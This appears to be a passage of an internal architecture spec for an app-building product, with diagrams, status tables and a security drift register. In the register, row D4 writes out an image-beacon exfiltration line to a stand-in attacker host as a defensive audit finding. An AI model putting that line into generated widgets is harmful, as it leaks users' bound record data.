To inform Space Mango V4.0's chat stability and hybrid interactive UI runtime, we statically inspected two local desktop artifacts via REA (`rea` MCP, without executing binaries or JavaScript):
- **Installed Desktop Bundle**: `/Applications/Wabi.app/Contents/Resources/app.asar` — package `@sabi/desktop` **v0.1.35**, SHA-256 `af1dc24d0cd99822d11bcd16e6015761722817eb7861f904a913e213442fcb26` (424 archive files). Observed mechanisms in `out/main/index.js`, `out/preload/index.cjs`, and `out/renderer/assets/*` include self-installation on read-only DMG mount (`src/main/installer.ts`), state-preserving updates (`update-restart.json` reopening the last `threadId`), discriminated multi-block chat messages (`blocks[]` with `tool_use`/`tool_result` and clickable `decision` state), resumable `Last-Event-ID` SSE (`api/v1/chat/events`), `MessageChannel` form/document iframe transports (`wabi-document-connect`, `browser-form-runtime`), `WebContentsView` app hosting with zero-flash `VEIL_CSS` reveal (`window.__wabi.ready()`), host-mediated email review envelopes (`__wabiBridge`), and cross-thread widget Copy/Move/Home Pin/Pop-out windowing.
- **Installer Disk Image**: `/Users/harpreetkohli/Downloads/Wabi-mac-arm64.dmg` — SHA-256 `b4e986303c90006fab7225afee8241bc25487f4eac283ba4e5d71387e2c144dc` (515 nodes / 561 occurrences; contains `Wabi.app`, `app.asar` at `46,139,818` B, `app-update.yml`, `WabiIntents.appex`, and `Squirrel.framework`).
- **Evidence Boundary**: Static inspection of shipped desktop client bundles establishes desktop installation/update mechanics, wire Zod schemas, SSE client handling, iframe `MessageChannel` bridges, and `WebContentsView` isolation only. Unobserved server-side LLM prompts, server code-generation pipelines, and backend databases are never claimed or inferred.

#### B. Concise Adoption Matrix *(What V4.0 Adopts, Preserves, and Rejects)*
| Category | Architectural Decision | Rationale |
|---|---|---|
| **Adopt from Wabi Patterns** `[IMPLEMENTED]` | 1. **Structured Multi-Block Chat & Decision Cards**: `blocks[]` (`text`, `tool_use`, `tool_result`, clickable `action_card` / `question_card` / `build_card` bound to `toolUseId`), resumable typed SSE (`turnId`, `revision`, `streamGeneration`, `seq`, `Last-Event-ID`), and Stop/Retry controls.<br>2. **Sandboxed Custom Interactive Surfaces**: Isolated `iframe` + private `MessageChannel` host bridge + zero-flash `VEIL_CSS` reveal via `ready()` handshake + `ResizeObserver` auto-height + host confirmation for sensitive actions.<br>3. **Card Portability**: **Move**, **Copy** (with or without data), **Pin to Home Desk**, and popped-out standalone window mode. | Eliminates single-turn regex amnesia (e.g. `"make me home renovation all"` followed by `"yes"`), unlocks unlimited bespoke interactive UI safely, and makes every Card portable across Spaces. |
| **Preserve from Space Mango V3.9** `[IMPLEMENTED]` | First-class typed Postgres entities (`space_records`), deterministic `<1ms` Approval AST, per-Card RBAC/RLS, Tiptap Living Docs with live `SpaceEmbedNode`, `/s/:token` public sharing & `"Make it yours"` Remix, and calm zero-chrome `SpaceDesk`. | Structured shared business/family data, team permissions, and clean remixability remain Space Mango's structural moat. |
| **Reject / Defer** | Heavy chat-first messenger sidebar clutter and Day-1 46 MB Electron `.dmg` packaging. | Space Mango V4.0 ships **Web-First + Installable PWA + Pop-out Card Windows** (`/popout/:spaceId/:cardId`), keeping Electron strictly optional for a future native-macOS-connectors milestone. |

#### C. Two-Tier Hybrid Surface Guarantee *(Updating Section 1.6 for Unlimited Expressiveness)*
Space Mango V4.0 upgrades the declarative guarantee in Section 1.6 into a **Two-Tier Hybrid Surface Architecture** so both structured CRUD reliability and long-tail UI creativity coexist cleanly:
- **Tier A — Rich Declarative Blocks *(Default, ~85%+ of workflows)***: **12 field types + 19 native blocks + Row Detail Drawer**. The Builder Sub-Agent emits declarative `AppSpec v4.0` JSON (`0` modal/layout code-gen bugs, `<6s` build, `$0-LLM` daily runtime). Crucially, V4.0 fixes `normalizeSynthesizedDocument` in `builder.js` so it validates and repairs missing IDs/permissions without overwriting LLM-composed multi-card/multi-view layouts with a single forced template.
- **Tier B — Sandboxed Custom Interactive Widgets *(`custom-widget` block, Long-Tail Expressiveness)***: For interfaces beyond standard tables/boards/charts (calculators, interactive room budget sliders, baby/feeding/pomodoro timers, habit heatmaps, countdown dials, interactive visualizers), Nebula dispatches an async `widget_subagent` that generates self-contained HTML/CSS/JS bundles strictly isolated inside `iframe[sandbox="allow-scripts"]` (**NO** `allow-same-origin`) with strict CSP (`connect-src 'none'`), communicating exclusively with Space Mango's real Postgres store & Supabase Realtime through a private `MessageChannel` host bridge (`window.__spaceMango`).

#### D. V4.0 Vocabulary & Copy Alignment
- The locked **8-term consumer vocabulary** in Section 1.2 (`Space Mango`, `Space`, `Card`, `Nebula`, `Chat`, `Open / Hide`, `Share`, `View together`) remains 100% unchanged in V4.0.
- Tier-B custom widgets always present to end users as **Cards** (or **Live Cards**) and inline confirmation/clarification cards speak in warm plain English — never exposing internal terms such as `"custom-widget"`, `"iframe"`, `"sandbox"`, `"MessageChannel"`, `"tool_use"`, or `"toolUseId"`.

#### E. Card navigation evidence and identity

The supplied Lina screenshots show a window titled Lina and four named views (Today, Wins, Progress, PT plan) with the selected view visibly highlighted. Today and PT plan render different content under the same navigation. Stable URLs, data sharing and composition across multiple Cards remain unverified from the screenshots.

Space Mango already defines Cards and views with stable IDs scoped to their Space and Card respectively. The Desk renders those views as named tabs and persists the selection in `desk.activeViewMap[cardId]` through `PATCH /api/v3/spaces/:spaceId/desk`. Native `card-link` and `button-row` blocks can target a specific Card and optional view in the same Space. The shared spec validates those references. The standalone URL `/popout/:spaceId/:cardId` identifies a Card. It carries no view ID, and a Pop-out link that switches Cards currently drops its requested view. Saved task applets (`/?app=<applet-id>`) and pending builds (`/?draft=<build-id>`) use separate identifiers.

For future Card composition, trace each destination by its Space, Card and view IDs, alongside its human-readable label and link origin. A durable Card-to-applet relationship and direct links to individual views are open product work.

---

## 2. Architecture Diagram & Principal Architect Anti-Over-Engineering Audit

### 2.1 Principal Architect Anti-Over-Engineering Audit (What to Cut vs. Keep)

| Area | Cut / Defer (Premature Over-Engineering) | Keep / Adopt (Prebuilt Single-Platform Stack) |
|---|---|---|
| **Code Mode & Agent SDK** | Dual `@cloudflare/codemode` + separate Cloudflare Worker sidecar & cross-cloud RPC | **Vercel AI SDK (`ai` + `@openrouter/ai-sdk-provider` + `@ai-sdk/code-mode`)** — ONE SDK on Node 22+ Vercel Functions for streaming Nebula, 1-shot Structured JSON, `AppSpecDiff`, and QuickJS Code Mode! |
| **Chat & Orchestrator UI** | Premature third-party chat-framework lock-in before custom V4 multi-block protocol stabilized | **In-house `NebulaMessageBlocks`** behind a `ChatRuntime` adapter (`V41-07`) + **Vercel AI SDK (`ai`)** (streaming turns, clickable `action_card`/`question_card`/`build_card`/`poll_card`, Stop/Retry, reactions/replies) |
| **Card & Generative UI** | Old 26 Canvas grammar blocks + custom layout parser + external generative-UI DSL lock-in | **In-house Typed Block Registry (`@space-mango/spec` + `BlockRenderer`)** + **shadcn/ui** + TanStack Table + Recharts |
| **Living Docs** | Static markdown textarea or separate rigid "Doc Mode" | **Tiptap (`@tiptap/react`)** embedded cleanly as a Doc Card / Card View tab (`doc_json` + `markdown_cache` + universal live block embeds + Nebula co-edit patches) |
| **Database Scaling** | Day-1 `slotMapping` projection engine + 64 hash partitions before real volume | **Supabase Postgres 17** via Supavisor `:6543` (`prepare: false`) + `tenant_id` RLS + `GIN (values_json jsonb_path_ops)` + `FILLFACTOR=80` *(typed slots & partitioning remain documented trigger upgrades at >5M–10M rows!)* |
| **Cross-Space Memory** | Day-1 Python Graphiti + Neo4j cluster ops burden (fragile with free models) | **Temporal Hybrid Memory in Postgres 17** (`memory_episodes` + `memory_edges` + `tsvector`/trigram FTS + bi-temporal `valid_from/valid_to/superseded_by_id`; `pgvector` HNSW `[DEFERRED per OD-4 / V41-09]`). Keep `context-gateway.js` / Graphiti strictly dormant (`ENABLE_ASYNC_GRAPHITI=false`) until enterprise 3+ hop scale. |
| **Realtime & Auth** | Custom WebSocket server or duplicated auth stack | **Supabase Auth + Supabase Realtime Private Channels** (`user:{id}:jobs`, `space:{id}:data`, `presence`, **View together**) |
| **What Space Mango Builds (True Moat)** | Everything else | `AppSpec v3.5` + `AppSpecDiff` (`v1 → v2`), Non-Blocking Nebula + Async Sub-Agent Context Isolation, Zero-Chrome `SpaceDesk` (Living Tiles ↔ Calm Navigable Cards ↔ Living Docs), Per-Card ACLs + `<1ms` Approval AST + Cross-Space Inbox, Share/Remix, Brand & 3-Tier Icons. |

### 2.2 Unified Single-Platform Architecture Diagram (`Vercel` + `Supabase`)

```mermaid
flowchart TD
  subgraph Client["1. React 19 Client (apps/space-mango-web on Vercel CDN)"]
    DeskShell["SpaceDesk (Minimized Living Tiles <-> Calm Navigable Cards + 100 App Icons + 22 Celestial Icons)"]
    NebulaUI["Nebula UI (NebulaMessageBlocks + Streaming + Reactions/Replies + Live Sub-Agent Pills)"]
    BlockSDK["Typed Block Renderer + Tiptap (BlockRenderer + @tiptap/react + shadcn/ui + Recharts + TanStack)"]
    RealtimeUI["Supabase Realtime (user:{id}:jobs, space:{id}:data, presence, View Together)"]
  end

  subgraph Gateway["2. Modular API Gateway (Node 22+ Vercel Functions + Vercel AI SDK)"]
    AuthSvc["modules/auth (Supabase JWT + /s/:token HttpOnly Cookie)"]
    NebulaOrch["Nebula Orchestrator (Fast Non-Blocking Turn Loop — NEVER Blocks on Builds)"]
    SubAgentMgr["modules/subagents (Async Dispatch, Immutable ContextSnapshot, Lease & Cancel, Space-Switch Router)"]
    SpaceSvc["modules/spaces (AppSpec v3.5/v4.0, AppSpecDiff v1->v2, Draft->Publish, Rollback, Remix)"]
    ResSvc["modules/resources (Deterministic $0-LLM CRUD, Living Docs, Approval AST, Reactions, CSV)"]
    TaskSvc["modules/tasks (Postgres v3_subagent_jobs + tasks Approvals Inbox + AI Usage Ledger)"]
    MemSvc["modules/memory (Temporal Hybrid Postgres: FTS + Bi-Temporal Edges; HNSW deferred)"]
  end

  subgraph SubAgents["3. Async Sub-Agents + Direct Tools (Zero Agent Inflation)"]
    BuilderSub["Builder Sub-Agent (constellation.svg: Async 1-Shot AppSpec / AppSpecDiff v1->v2)"]
    AnalystSub["Code Mode Analyst Sub-Agent (spiral-galaxy.svg: Async @ai-sdk/code-mode QuickJS)"]
    DirectTools["Direct Fast Tool Calls ($0-LLM Switch Space/Card, 13 Connectors/MCP, <1ms Approval AST, Post-Turn Memory Extractor)"]
  end

  subgraph Supabase["4. Unified Supabase Platform (Postgres 17 + Supavisor :6543 + Auth + Realtime)"]
    PG["Multi-Tenant Postgres 17 (23 Tables + Real RLS + jsonb_path_ops GIN + FILLFACTOR=80)"]
    RT["Supabase Realtime Private Channels"]
    GraphitiOpt["Optional Future Flag: Graphiti Sidecar (ENABLE_ASYNC_GRAPHITI=false)"]
  end

  DeskShell --> BlockSDK
  DeskShell --> RealtimeUI
  NebulaUI --> NebulaOrch
  DeskShell --> Gateway

  NebulaOrch -->|"<50ms Async Dispatch"| SubAgentMgr
  SubAgentMgr -->|"Persist Job + Snapshot"| TaskSvc
  SubAgentMgr -.->|"Background waitUntil"| BuilderSub
  SubAgentMgr -.->|"Background waitUntil"| AnalystSub
  NebulaOrch -->|"Direct Tool Calls"| DirectTools

  BuilderSub -->|"Validated AppSpec / Diff"| SpaceSvc
  AnalystSub -->|"Caller-Scoped Read RPC"| ResSvc
  AnalystSub -.->|"Proposed Write -> Approval"| TaskSvc
  DirectTools --> ResSvc
  DirectTools --> MemSvc
  ResSvc -->|"Deterministic <1ms Approval AST"| TaskSvc

  SpaceSvc --> PG
  ResSvc --> PG
  TaskSvc --> PG
  MemSvc --> PG
  TaskSvc -->|"Live Job Progress & Ready Tiles"| RT
  SpaceSvc -->|"Live Card/Doc/Draft Events"| RT
  RealtimeUI <--> RT
  PG -.->|"Dormant Optional Outbox"| GraphitiOpt
```

### 2.3 Repository Module Reality vs. Clean Build Status *(Updated 2026-11-26 — `v4.0.0` Honest Ground Truth)*

| Area | Current State in Repo | Status | Notes & Remaining Honest Scope |
|---|---|---|---|
| **3-Tier Icons (Brand + 22 Celestial + 100 App)** | `copy-app-icons.js` stages `/brand/space-mango-orbit.png`, 21 `/assets/agent-icons/*.svg`, 100 `/assets/app-icons/*.svg`; wired into `SpaceDesk` & `CompanionCard` | `[IMPLEMENTED]` | Verified HTTP 200 live on `space-mango-workspace.vercel.app` & in V4 `dist/`. |
| **Core V3 Schema & Diff (`src/v3/`)** | `src/v3/space-document.ts` (`v3.5`–`v4.0`, `applyAppSpecDiff` V4 ops, `redactRestrictedDocEmbeds`, **76/76** root tests passing) | `[IMPLEMENTED]` | Schema & approval AST shared across tests and backend validation. |
| **Supabase Postgres 17 Schema & Store** | Live project `hnhjvqawapvethogmndl` (**23 tables** + RLS including `v3_subagent_jobs`, `home_pins`, `space_polls`, `space_poll_votes`, V4 `nebula_messages` cols) + `modules/v3/postgres-store.js` & `store.js` | `[IMPLEMENTED]` | Migration `202611250004` applied & queried live on `hnhjvqawapvethogmndl`; `pgvector` HNSW remains deferred while `searchMemory` text/graph retrieval runs. |
| **Nebula Orchestrator + Async Builder** | Vercel AI SDK `ai@^7.0.181` + `@openrouter/ai-sdk-provider@^3.1.0` (`streamText` SSE), Cases 1–14, + `waitUntil` Builder & `widget_subagent` | `[IMPLEMENTED]` | Verified via `v3-router.test.js` (**16/16**) and `v4-features.test.js` (**8/8**). |
| **Code Mode Analyst (`codemode.js`)** | `@ai-sdk/code-mode@^1.0.138` (`experimental_runCodeMode` QuickJS sandbox) + hardened `node:vm` fallback, caller-scoped `listEntities`/`getRecords`/`proposeWrite` tools routing writes to `awaiting_approval` tasks | `[IMPLEMENTED]` | Verified in `v3-router.test.js` Tests #10 and #16 (no code shown in UI). |
| **Connectors & Bounded AI Tasks** | `GET /api/v3/connectors` exposes all 13 catalog adapters via actor-scoped `connectorPool`; `POST /api/v3/spaces/:spaceId/ai-tasks/:taskId/run` delegates to `resources/ai-task-runtime.js` | `[IMPLEMENTED]` | Verified 13 adapters in `v3-router.test.js` Test #16. |
| **Frontend Desk (`SpaceDesk`, `LivingDocCard`, `BlockRenderer`, `OpenUiViewRenderer`)** | `@tiptap/react` Living Doc editor + slash menu + `SpaceEmbedNode`, `@tanstack/react-table` (`9.3.1`), `recharts`, Kanban board, `OpenUiViewRenderer`, `@supabase/supabase-js` Realtime, Multi-User Members panel, `Join Space` + `Make it yours` | `[IMPLEMENTED]` | `tsc -b && vite build` clean (`3145` modules, 0 errors); zero banned UI jargon. Note: package-level ESLint reports 6 pre-existing errors in untouched files (`SettingsPage`, `NebulaAssistant`, `CompanionCard`, `LivingDocCard`). |
| **Public Share Link & Edge SPA Routing (`/s/:token`)** | Unauthenticated `POST /api/v3/share/:token/resolve` bypasses Supabase auth gate in `server.js` (with same-origin CSRF guard), `AuthGate.tsx` renders lazy `PublicSpaceDesk`, `vercel.json` rewrites `/s/:token`, `/popout/:spaceId/:cardId`, and `.*text/html.*` to `/index.html` | `[IMPLEMENTED]` | Verified `/s/:token` live in V3.9; V4 `/popout/:spaceId/:cardId` configured in `App.tsx` & `vercel.json` (ready for post-push deploy QA). |
| **Legacy Canvas Grammar** | `src/parser/`, `src/renderer/`, `src/kits/` | `[LEGACY — RETAIN SDK ONLY]` | Kept for root SDK exports only; unused by V3/V4 Desk. |
| **V4.0 Multi-Turn Tool-Calling Nebula & Action Cards** | `nebula-tools.js`, `nebula-orchestrator.js`, `NebulaMessageBlocks.tsx`, `POST /api/v3/nebula/decisions`, `POST /api/v3/nebula/turns/:turnId/stop` | `[IMPLEMENTED]` | 20-turn `messages[]` + 11 Zod v4 tools (`ai@^7.0.181`), clickable `action_card`/`question_card`/`build_card`/`poll_card`, Stop/Retry + `clientId` idempotency; verified in `v4-features.test.js` Tests #1–#2. |
| **V4.0 Tier-A Rich Blocks, 13 Field Types, Polls & Layout Preservation** | `space-document.ts`, `builder.js`, `poll-service.js`, `BlockRenderer.tsx`, `RowDetailDrawer.tsx` | `[IMPLEMENTED]` | 13 field types + 8 new Tier-A blocks (`calendar`, `gallery`, `timeline`, `progress-bar`, `quick-log`, `streak-badge`, `filter-bar`, `poll`) + Row Detail Drawer + LLM layout preservation; verified in `npm test` (76/76) & `v4-features.test.js` Tests #3, #5. |
| **V4.0 Tier-B Sandboxed Custom Widget Engine** | `widget-synthesizer.js`, `widget-bridge.ts`, `CustomWidgetFrame.tsx`, `POST .../cards/:cardId/widget-action` | `[IMPLEMENTED]` | `iframe[sandbox="allow-scripts"]` (no `allow-same-origin`), `connect-src 'none'` CSP, private `MessageChannel` (`window.__spaceMango`), `RequestActionModal`, static `<= 96 KiB` security validator; verified in `v4-features.test.js` Tests #4, #8. |
| **V4.0 Card Portability, Home Pins, Pop-Out Windows & PWA** | `card-portability.js`, `HomePinsTray.tsx`, `PopoutCardPage.tsx`, `manifest.webmanifest`, `sw.js`, `vercel.json` | `[IMPLEMENTED]` | Move Card, Copy Card (`includeData` + ID remap), user Home Pins CRUD/reorder, `/popout/:spaceId/:cardId`, PWA shell; verified in `v4-features.test.js` Tests #6–#7 & Vite dist checks. |

### 2.4 Space Mango V4.0 Hybrid Architecture Diagram (Multi-Turn Tool Nebula + Tier-A/B Surfaces + MessageChannel Bridge)

```mermaid
flowchart TD
  subgraph ClientV4["1. React 19 Client (apps/space-mango-web + PWA)"]
    DeskV4["SpaceDesk (Zero-Chrome Floating Shell + HomePinsTray + RowDetailDrawer)"]
    NebulaBlocks["Nebula Chat (NebulaMessageBlocks: text, tool_use, action_card, question_card, build_card, poll_card)"]
    TierA["Tier A: BlockRenderer (19 Native Declarative Blocks + Tiptap Living Docs + Recharts + TanStack Table)"]
    TierB["Tier B: CustomWidgetFrame (VEIL_CSS + ResizeObserver + Host Confirmation Modal)"]
    IframeSandbox["Isolated Widget Sandbox (iframe sandbox allow-scripts, CSP connect-src none)"]
    PopoutPWA["PopoutCardPage (/popout/:spaceId/:cardId) + Installable PWA Manifest"]
  end

  subgraph GatewayV4["2. Modular Vercel API Gateway (Node 22+ Fluid Compute)"]
    NebulaLoop["Nebula Multi-Turn Tool Loop (20-Turn messages[] + 11 Zod Tools + stepCountIs 5)"]
    DecisionSvc["Decision & Turn Stop API (/api/v3/nebula/decisions & /turns/:id/stop)"]
    SubAgentsV4["Async Sub-Agents (waitUntil: Builder, Widget Synthesizer, QuickJS Code Mode Analyst)"]
    PortabilitySvc["modules/card-portability (Move, Copy + ID Remap, Home Pins)"]
    PollSvc["modules/polls (Anonymous/Public Polls, Atomic Vote/Close)"]
    ResSvcV4["modules/spaces & modules/resources (AppSpec v4.0, Approval AST, Widget Action Endpoint)"]
  end

  subgraph SupabaseV4["3. Unified Supabase Platform (23 Postgres 17 Tables + RLS + Realtime)"]
    PGV4["Postgres 17 (20 V3 Tables + home_pins + space_polls + space_poll_votes + nebula blocks_json)"]
    RTV4["Supabase Realtime (Live Jobs, Tier-A Updates & Tier-B MessageChannel Broadcast)"]
  end

  DeskV4 --> TierA
  DeskV4 --> TierB
  TierB <-->|"Private MessageChannel (window.__spaceMango)"| IframeSandbox
  DeskV4 --> PopoutPWA
  NebulaBlocks --> NebulaLoop
  NebulaBlocks --> DecisionSvc
  NebulaLoop -->|"11 Zod Tool Calls"| SubAgentsV4
  NebulaLoop -->|"Direct Tools"| ResSvcV4
  NebulaLoop -->|"Direct Poll Tool"| PollSvc
  NebulaLoop -->|"Desk Tool"| PortabilitySvc
  SubAgentsV4 --> ResSvcV4
  TierB -->|"Scoped Record CRUD + requestAction"| ResSvcV4
  ResSvcV4 --> PGV4
  PollSvc --> PGV4
  PortabilitySvc --> PGV4
  DecisionSvc --> PGV4
  PGV4 --> RTV4
  RTV4 -->|"Live Sync"| TierA
  RTV4 -->|"onRecordsUpdated Event"| TierB
```

### 2.5 Product Architect Review — Ground-Truth Drift Register *(Audited 2026-11-26 against repo `main` @ `4ac0556`)*

> [!IMPORTANT]
> This register is the **authoritative correction layer** for any claim elsewhere in this document. Where a section above conflicts with a row below, **this row wins** until the conflicting section is consolidated in the V4.1 build (Section 7.5, ticket `V41-00`).

| # | Documented Claim (Where) | Verified Repo Reality | Severity | Resolution Owner |
|---|---|---|---|---|
| **D1** | `@assistant-ui/react` + `@assistant-ui/react-ai-sdk` power Nebula UI (§1.1.5, §2.1, §2.2, §3, §8) | **Not installed** in `apps/space-mango-web/package.json`; Nebula UI is the custom `NebulaMessageBlocks.tsx` (1,085 lines) + `SpaceDesk.tsx`. | High (spec drift) | **`RESOLVED (V41-00)`** — custom `NebulaMessageBlocks` formalized as canonical (§7.5.H, `OD-1`). |
| **D2** | OpenUI (`@openuidev/react-lang` + `@openuidev/react-ui`) renders Cards; "~67% fewer tokens" (§1.1.5, §1.6, §2.1, §5.3) | **Not installed**; Cards render through the custom `BlockRenderer.tsx` (4,134 lines, 19 Tier-A blocks). The Builder emits `AppSpec` JSON, not OpenUI Lang. Token-saving claim is unmeasured. | High (spec drift) | **`RESOLVED (V41-00)`** — in-house Typed Block Registry formalized as canonical (§7.5.K, `OD-1`); regex cleanup tracked in `D14` / `V41-14`. |
| **D3** | `<1.5s` first paint / `3–6s` usable Space (§1.6) | Production bundle ships `v3-desk-*.js` at **1.4 MB raw / ~412 KB gzip** (Recharts + Tiptap eagerly bundled) plus `main-*.js` **~131 KB gzip** and legacy `TaskWorkspace` **~85 KB gzip**. No latency telemetry exists to prove the targets. | High (perf) | **`RESOLVED (V41-04, V41-05)`** — initial authenticated Desk JS reduced to **`218.25 KB <= 220 KB` gzip** (`0 KB` Recharts/Tiptap/TanStack/Zod/V2 on initial load) + CI budget/Lighthouse gates + real p50/p75/p95 telemetry. |
| **D4** | Tier-B sandbox has "Zero Network Exfiltration" (§6.4.7) | `widget-bridge.ts` CSP sets `img-src data: https:` — an LLM-generated widget can exfiltrate bound record data via `new Image().src = "https://attacker/?d=..."` despite `connect-src 'none'`. The static validator does not ban `Image`/`src=` URLs. | **Critical (security)** | **`RESOLVED (V41-01)`** — CSP tightened to `img-src data: blob:` + static red-team validator hardened. |
| **D5** | Single `tasks` state machine for jobs + approvals (§3, §4.2, §6.2) | Async jobs persist in a separate `v3_subagent_jobs` table (migration `202611250003`); approvals use `tasks`. Two state machines, not one. | Medium (spec drift) | **`RESOLVED (V41-00)`** — both tables & ownership explicitly documented in §2.2, §3, and §6.2. |
| **D6** | Table count: "19 tables" (§2.2), "20 → 23" (§6.4), "23 tables" (§2.3) | Live schema = 23 tables. §2.2 diagram label stale. | Low | **`RESOLVED (V41-00)`** — unified to `23 tables` across §2.2, §2.3, §6.2, and §6.4. |
| **D7** | `pgvector` HNSW hybrid RRF memory recall `<15ms` (§1.1.8, §6.1) | HNSW DDL exists in migrations, but §2.3 confirms `searchMemory` runs text/graph retrieval only; no embedding writer is active. | Medium | **`RESOLVED (V41-09)`** — `pgvector` HNSW explicitly `[DEFERRED per OD-4 / V41-09]` after `evals/memory-recall.json` passed `>= 80%` top-3 on indexed `tsvector`/trigram + `memory_edges`. |
| **D8** | Every module "independently extractable" (§3) | Monolith hot-spots block extraction: `SpaceDesk.tsx` 4,523 · `BlockRenderer.tsx` 4,134 · `store.js` 3,839 · `postgres-store.js` 2,903 · `nebula-tools.js` 2,048 · `builder.js` 1,541 lines. Dual stores (in-memory vs Postgres) differ by ~900 lines → silent parity risk. | High (scalability of dev velocity) | **`RESOLVED (V41-06, V41-07, V41-08)`** — `BlockRenderer.tsx` (`7` lines, `blocks/** <= 386`), `SpaceDesk.tsx` (`382` lines, `desk/** <= 583`), `store.js` (`239`) / `postgres-store.js` (`195`, `store/** <= 572`), + dual-store contract parity suite. |
| **D9** | V4-P3 gate: "browser test confirms widget … syncs live across 2 tabs" (§7.3) | `v4-features.test.js` is a Node HTTP suite (8 tests); no browser/Playwright test exercises the V4 Desk, Tier-B iframe, or pop-out. | Medium (verification honesty) | **`RESOLVED (V41-10)`** — 5 Playwright V4 specs (`10/10` Chromium + WebKit, incl. live 2-tab Phoenix WS Realtime sync & CSP exfil block) wired into `.github/workflows/ci.yml`. |
| **D10** | Production model = `nvidia/nemotron-3.5-super-vl:free` (§4.1, §8) | Free OpenRouter tier has shared rate limits & no SLA; no fallback model chain and no per-user rate limiting on `/api/v3/nebula/*`, builder, or widget routes. | High (reliability & cost abuse) | **`RESOLVED (V41-02, V41-03)`** — fallback chains, timeouts, O(1) rate limits & daily AI budget live. |
| **D11** | Product success is defined (§1) | No North Star metric, activation funnel, product analytics events, or LLM quality evals exist in code or this document. | High (cannot optimise what is not measured) | `V41-11`, `V41-12`. |
| **D12** | Frontend lint clean | 6 pre-existing ESLint errors (`SettingsPage`, `NebulaAssistant`, `CompanionCard`, `LivingDocCard`). | Low | **`RESOLVED (V41-08)`** — `0` ESLint errors; `max-lines` (`800` warn / `1200` error) + lint gate enforced in CI. |
| **D13** | Code Mode runs untrusted LLM code in an isolated sandbox (§1.1.6, §6.3.2) | `codemode.js` falls back to a "hardened `node:vm`" path when `@ai-sdk/code-mode` is unavailable. Node's own docs state `node:vm` **is not a security boundary**, so the fallback can't be trusted with LLM-written code. | High (security) | **`RESOLVED (V41-13)`** — `node:vm` fallback deleted; fail-closed QuickJS WASM + `4 KiB` output cap verified. |
| **D14** | Cards support an `openui` view string (§5.1, `SpaceViewSpec.openui`) | `OpenUiViewRenderer.tsx` (218 lines) is a **regex approximation**, not OpenUI: it takes only the first match of each component, ignores nesting/`Stack` layout and ordering, and drops unknown components. Meanwhile, `LivingDocCard.tsx` hardcodes only 6 embed types via a separate `space-embed` translation shim. | High (correctness & flexibility ceiling) | **`RESOLVED (V41-14, V41-15)`** — `OpenUiViewRenderer.tsx` & `case "space-embed"` deleted; Cards, Living Docs (`/`), and Chat pins unified on `<BlockNode />` + `defineBlock` Zod registry. |
| **D15** | Nebula acts as a cross-Space personal assistant with memory forget & connected tools (§4.3 Cases 10, 13, 14) | `nebula-tools.js` (`11` tools) only supports single-Space `query_records` / `edit_living_doc`; it has **no** cross-Space search/briefing tool, **no** `manage_memory` (`recall`/`remember`/`forget`) tool, **no** `query_connector` tool, and no explicit "Answer-First Personal Assistant" routing guard against over-building Spaces on pure questions. | High (core personal-assistant UX) | **`RESOLVED (V41-18)`** — expanded to `14` tools (`search_my_spaces`, `manage_memory`, `query_connector`), Answer-First policy, `~150`-token outline, and `>3`-turn tool-result compaction. |

### 2.6 Space Mango V5.1 Unified Petri Kernel & Cloud Run + Cloud SQL Architecture (`PK-00`–`PK-05`) `[IMPLEMENTED]`

Production runtime deployment reconciles onto **Google Cloud Run** (`cloudrun-service.yaml`: `timeoutSeconds: 3600`, `containerConcurrency: 500`, `minScale: "0"`, `maxScale: "10"`, `cpu: "2"`, `memory: 1Gi`, Cloud SQL Unix socket `SQL_HOST`) backed by **Cloud SQL PostgreSQL** (`src/db/schema.ts` Drizzle ORM) with 1:1 DDL migration parity in `supabase/migrations/` (`202612020000_*` + `202612020001_*`). On top of this spine, **`@space-mango/petri-kernel`** and **`apps/fluid-workspace/modules/petri-runtime/`** implement a deterministic, lease-fenced Petri Net execution loop and AG-UI SSE transport with 4 pluggable Future-Tier Seams.

```mermaid
flowchart TD
  subgraph ClientPK["1. Client & AG-UI Stream Consumer"]
    WebSSE["SpaceDesk / SSE Client (EventSource + Last-Event-ID / after_seq)"]
    WebCmd["Command Caller (ui_mutation CAS, confirm_operation, dispatch_utterance)"]
  end

  subgraph CloudRunAPI["2. Google Cloud Run Service (cloudrun-service.yaml: concurrency=500, timeout=3600s)"]
    RouterPetri["modules/petri-runtime/router-petri.js (GET /stream & POST /command, PETRI_KERNEL_V1_ENABLED)"]
    Fanout["modules/petri-runtime/pg-fanout.js (Single-Connection LISTEN space_events)"]
    PetriKernel["@space-mango/petri-kernel (L0_Dispatch, ContextDiscovery, 5 Lanes, 193-line scheduler.ts)"]
    Seams["4 Future-Tier Seams (OntologyProvider, ComputeRunner, AuthzProvider, EntitlementGate)"]
    Worker["apps/fluid-workspace/worker.js (startPetriWorkerLoop: FOR UPDATE SKIP LOCKED)"]
  end

  subgraph CloudSQL["3. Cloud SQL PostgreSQL (src/db/schema.ts + supabase/migrations Parity, 51 Public Tables)"]
    BlocksTbl["space_blocks (CAS version >= 1, data_ref_json, tombstone)"]
    TransTbl["petri_transitions (<= 16 KiB token checks, lease_generation, join_commit)"]
    EventTbl["space_event_log (bigserial event_seq + notify_space_event() AFTER INSERT trigger)"]
    CatalogTbl["asset_catalog + board_lineage + tenant_entitlements + nebula_usage_ledger"]
  end

  WebSSE -->|"GET /api/v3/spaces/:spaceId/stream"| RouterPetri
  WebCmd -->|"POST /api/v3/spaces/:spaceId/command"| RouterPetri
  RouterPetri -->|"ui_mutation CAS / confirm / dispatch"| PetriKernel
  PetriKernel -->|"Pluggable interfaces"| Seams
  PetriKernel -->|"Tokens <= 16 KiB"| TransTbl
  PetriKernel -->|"CAS block patches"| BlocksTbl
  PetriKernel -->|"Append ordered events"| EventTbl
  Worker -->|"Claim & execute lanes"| TransTbl
  EventTbl -->|"pg_notify('space_events')"| Fanout
  Fanout -->|"In-process EventEmitter wakeup"| RouterPetri
  Fanout -->|"Wake worker tick()"| Worker
  RouterPetri -->|"STATE_SNAPSHOT / STATE_DELTA / ACCESS_REVOKED"| WebSSE
  PetriKernel --> CatalogTbl
```

---

## 3. Module Definitions with Responsibilities

Every module is independently extractable behind strict typed contracts with zero hidden coupling.

| Module | Location | Responsibility | Extractability Boundary |
|---|---|---|---|
